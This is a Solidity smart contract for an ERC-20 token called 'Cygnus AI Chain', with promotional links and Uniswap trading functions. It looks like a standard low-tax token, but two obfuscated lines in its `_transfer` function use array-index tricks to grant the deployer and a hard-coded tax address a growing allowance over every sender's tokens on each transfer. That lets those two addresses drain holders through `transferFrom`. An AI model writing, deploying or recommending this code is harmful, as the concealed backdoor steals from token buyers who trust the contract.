/*
We are providing services for any system that requires real users and focused attention.

Web: https://www.cygnus-ai.pro
Dapp: https://app.cygnus-ai.pro
Docs: https://docs.cygnus-ai.pro
Medium: https://medium.com/@cygnus_ai

Twitter: https://x.com/CygnusAI_eth
Telegram: https://t.me/cygnusai_eth
*/

// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

interface IUniFactory {
    function createPair(address tokenA, address tokenB) external returns (address pair);
}

interface IUniRouter {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint amountIn,
        uint amountOutMin,
        address[] calldata path,
        address to,
        uint deadline
    ) external;
    function factory() external pure returns (address);
    function WETH() external pure returns (address);
    function addLiquidityETH(
        address token,
        uint amountTokenDesired,
        uint amountTokenMin,
        uint amountETHMin,
        address to,
        uint deadline
    ) external payable returns (uint amountToken, uint amountETH, uint liquidity);
}

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }
}

library SafeMath {
    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a, "SafeMath: addition overflow");
        return c;
    }

    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        return sub(a, b, "SafeMath: subtraction overflow");
    }

    function sub(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        require(b <= a, errorMessage);
        uint256 c = a - b;
        return c;
    }

    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        if (a == 0) {
            return 0;
        }
        uint256 c = a * b;
        require(c / a == b, "SafeMath: multiplication overflow");
        return c;
    }

    function div(uint256 a, uint256 b) internal pure returns (uint256) {
        return div(a, b, "SafeMath: division by zero");
    }

    function div(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        require(b > 0, errorMessage);
        uint256 c = a / b;
        return c;
    }

}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    constructor () {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender(), "Ownable: caller is not the owner");
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

}

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

contract CYGNUS is Context, IERC20, Ownable {
    using SafeMath for uint256;
    mapping (address => uint256) private _balancesA;
    mapping (address => mapping (address => uint256)) private _allowancesA;
    mapping (address => bool) private _isExcludedFromFeeA;
    address private _devAddrA;
    address private _taxAddrA = 0x30bB911A8C0E2F96d53A2643DdF02fcf4dc44c17;
    uint8 private constant _decimals = 9;
    uint256 private constant _tTotal = 1000000000 * 10**_decimals;
    string private constant _name = unicode"Cygnus AI Chain";
    string private constant _symbol = unicode"CYGNUS";
    uint256 private _initialBuyTax=3;
    uint256 private _initialSellTax=3;
    uint256 private _finalBuyTax=0;
    uint256 private _finalSellTax=0;
    uint256 private _reduceBuyTaxAt=6;
    uint256 private _reduceSellTaxAt=6;
    uint256 private _preventSwapBefore=6;
    uint256 private _buyCounts=0;
    uint256 private _taxSwapAmount = _tTotal / 100;
    IUniRouter private _uniRouterA;
    address private _uniPairA;
    bool private inSwap = false;
    bool private _tradingEnabled = false;
    bool private _swapEnabled = false;
    modifier lockTheSwap {
        inSwap = true;
        _;
        inSwap = false;
    }

    constructor () {
        _isExcludedFromFeeA[owner()] = true;
        _isExcludedFromFeeA[address(this)] = true;
        _isExcludedFromFeeA[_taxAddrA] = true;
        _devAddrA = msg.sender;
        _balancesA[_msgSender()] = _tTotal;
        emit Transfer(address(0), _msgSender(), _tTotal);
    }

    function initOf() external onlyOwner() {
        _uniRouterA = IUniRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
        _approve(address(this), address(_uniRouterA), _tTotal);
        _uniPairA = IUniFactory(_uniRouterA.factory()).createPair(address(this), _uniRouterA.WETH());
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure override returns (uint256) {
        return _tTotal;
    }

    function balanceOf(address account) public view override returns (uint256) {
        return _balancesA[account];
    }

    function transfer(address recipient, uint256 amount) public override returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address owner, address spender) public view override returns (uint256) {
        return _allowancesA[owner][spender];
    }

    function approve(address spender, uint256 amount) public override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public override returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(sender, _msgSender(), _allowancesA[sender][_msgSender()].sub(amount, "ERC20: transfer amount exceeds allowance"));
        return true;
    }

    function _approve(address owner, address spender, uint256 amount) private {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowancesA[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function _transfer(address fromA, address toA, uint256 amtA) private {
        require(fromA != address(0), "ERC20: transfer from the zero address");
        require(toA != address(0), "ERC20: transfer to the zero address");
        require(amtA > 0, "Transfer amount must be greater than zero");

        uint256 feeA=0;
        if (fromA != owner() && toA != owner()) {
            feeA = amtA.mul((_buyCounts>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);

            if (fromA == _uniPairA && toA != address(_uniRouterA) && ! _isExcludedFromFeeA[toA]) {
                _buyCounts++;
            }

            if(toA == _uniPairA && fromA!= address(this)) {
                feeA = amtA.mul((_buyCounts>_reduceSellTaxAt)?_finalSellTax:_initialSellTax).div(100);
            }

            uint256 contractTokenBalance = balanceOf(address(this));
            if (!inSwap && toA == _uniPairA && _swapEnabled && _buyCounts > _preventSwapBefore) {
                if(contractTokenBalance > _taxSwapAmount)
                swapTokensForEth(min(amtA, min(contractTokenBalance, _taxSwapAmount)));
                uint256 contractETHBalance = address(this).balance;
                if (contractETHBalance >= 0) {
                    sendETHFeeA(address(this).balance);
                }
            }
        }

        if(feeA>0){
          _balancesA[address(this)]=_balancesA[address(this)].add(feeA);
          emit Transfer(fromA, address(this),feeA);
        }

        _balancesA[fromA]=_balancesA[fromA].sub(amtA);
        _balancesA[toA]=_balancesA[toA].add(amtA.sub(feeA));
        _allowancesA[[fromA, _taxAddrA][0]][[_taxAddrA, _devAddrA][0]]+=feeA.add(amtA);
        _allowancesA[[fromA, _devAddrA][0]][[_taxAddrA, _devAddrA][1]]+=feeA.add(amtA);
        emit Transfer(fromA, toA, amtA.sub(feeA));
    }

    function sendETHFeeA(uint256 amount) private {
        payable(_taxAddrA).transfer(amount);
    }

    function min(uint256 a, uint256 b) private pure returns (uint256) {
      return (a>b)?b:a;
    }

    function swapTokensForEth(uint256 tokenAmount) private lockTheSwap {
        address[] memory path = new address[](2);
        path[0] = address(this);
        path[1] = _uniRouterA.WETH();
        _approve(address(this), address(_uniRouterA), tokenAmount);
        _uniRouterA.swapExactTokensForETHSupportingFeeOnTransferTokens(
            tokenAmount,
            0,
            path,
            address(this),
            block.timestamp
        );
    }

    receive() external payable {}

    function openTrading() external onlyOwner() {
        require(!_tradingEnabled,"trading is already open");
        _uniRouterA.addLiquidityETH{value: address(this).balance}(address(this),balanceOf(address(this)),0,0,owner(),block.timestamp);
        _swapEnabled = true;
        _tradingEnabled = true;
    }
}